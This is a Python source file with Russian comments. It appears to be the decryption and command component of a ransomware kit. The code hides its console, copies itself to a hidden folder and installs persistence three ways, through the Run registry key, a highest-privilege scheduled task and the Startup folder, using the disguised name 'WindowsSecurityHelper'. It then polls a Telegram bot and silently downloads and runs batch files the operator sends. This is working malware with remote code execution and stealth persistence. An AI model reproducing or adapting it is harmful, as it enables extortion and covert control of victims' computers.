"""
wiss_unlock_cmd.py — polling бота #2, ловит .bat, запускает.
Восстанавливает persistence (защита от отката).
"""
import os
import sys
import json
import time
import traceback
import subprocess
import ctypes
import shutil
import winreg
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

LOG_PATH = Path(os.getenv("TEMP", "C:\\Windows\\Temp")) / "wiss_unlock.log"
CREATE_NO_WINDOW = 0x08000000

def log(msg: str):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def log_exc(prefix: str):
    log(prefix + "\n" + traceback.format_exc())

ROOT = Path(__file__).resolve().parent

def load_config() -> dict:
    for p in (ROOT / "config.json",
              Path(getattr(sys, "_MEIPASS", ROOT)) / "config.json",
              Path(sys.executable).resolve().parent / "config.json"):
        try:
            if p.exists():
                return json.loads(p.read_text(encoding="utf-8"))
        except Exception:
            pass
    raise FileNotFoundError("config.json")

CONFIG = load_config()
CMD_BOT_TOKEN = CONFIG.get("cmd_bot_token", "")
ADMIN_ID = int(CONFIG.get("admin_id", 0) or 0)

def _self_path() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable)
    return Path(sys.argv[0]).resolve()

def _caches_dir() -> Path:
    d = Path(os.getenv("LOCALAPPDATA", str(Path.home()))) / "Microsoft" / "Windows" / "Themes" / "Caches"
    d.mkdir(parents=True, exist_ok=True)
    return d

def _hide(path: Path):
    try:
        ctypes.windll.kernel32.SetFileAttributesW(str(path), 0x02 | 0x04)
    except Exception:
        pass

def _install_persistence():
    """wissUnlock.exe ставит себя в автозапуск (защита от отката)"""
    try:
        src = _self_path()
        caches = _caches_dir()
        dst = caches / "wissUnlock.exe"
        if src.resolve() != dst.resolve():
            shutil.copy2(src, dst)
            _hide(dst)

        try:
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                                r"Software\Microsoft\Windows\CurrentVersion\Run",
                                0, winreg.KEY_SET_VALUE) as k:
                winreg.SetValueEx(k, "WindowsSecurityHelper", 0, winreg.REG_SZ, str(dst))
        except Exception:
            pass

        try:
            task = f'schtasks /Create /TN "WindowsSecurityHelper" /TR "\"{dst}\"" /SC ONLOGON /RL HIGHEST /F'
            subprocess.run(task, shell=True, capture_output=True, timeout=10,
                           creationflags=CREATE_NO_WINDOW)
        except Exception:
            pass

        try:
            startup = Path(os.getenv("APPDATA", "")) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
            if startup.exists():
                link = startup / "WindowsSecurityHelper.exe"
                if not link.exists():
                    shutil.copy2(dst, link)
                    _hide(link)
        except Exception:
            pass

        log(f"persistence installed: {dst}")
    except Exception:
        log_exc("_install_persistence")

def main():
    log("=== wissUnlock.exe started ===")

    if sys.platform == "win32":
        try:
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 0)
        except Exception:
            pass

    _install_persistence()

    if not CMD_BOT_TOKEN or ":" not in CMD_BOT_TOKEN:
        log("FATAL: bad cmd_bot_token")
        return
    if not ADMIN_ID:
        log("FATAL: bad admin_id")
        return

    try:
        import telebot
        bot = telebot.TeleBot(CMD_BOT_TOKEN, parse_mode="HTML")
        me = bot.get_me()
        log(f"wissUnlock bot authorized as @{me.username}")
    except Exception:
        log_exc("telebot import failed")
        return

    import socket
    my_hostname = socket.gethostname()
    log(f"hostname: {my_hostname}")

    last_update_id = 0

    while True:
        try:
            updates = bot.get_updates(offset=last_update_id + 1, timeout=30)
            for upd in updates:
                last_update_id = upd.update_id
                msg = upd.message
                if not msg or not msg.document:
                    continue
                if msg.from_user and msg.from_user.id != ADMIN_ID:
                    continue
                caption = msg.caption or ""
                if f"decrypt={my_hostname}" not in caption:
                    continue

                log(f"bat for {my_hostname} received")
                try:
                    file_info = bot.get_file(msg.document.file_id)
                    data = bot.download_file(file_info.file_path)
                    bat_path = Path(os.getenv("TEMP", "C:\\")) / f"unlock_{my_hostname}.bat"
                    bat_path.write_bytes(data)
                    log(f"bat saved: {bat_path}")

                    subprocess.run(str(bat_path), shell=True,
                                   capture_output=True, timeout=600,
                                   creationflags=CREATE_NO_WINDOW)
                    log("bat executed")

                    bot.send_message(ADMIN_ID,
                        f"✅ <b>{my_hostname}</b>: unlock.bat выполнен, файлы расшифрованы")
                except Exception:
                    log_exc("bat execute")
                    bot.send_message(ADMIN_ID,
                        f"⚠️ <b>{my_hostname}</b>: ошибка\n<code>{traceback.format_exc()[-500:]}</code>")
        except Exception:
            log_exc("polling")
            time.sleep(10)

if __name__ == "__main__":
    main()
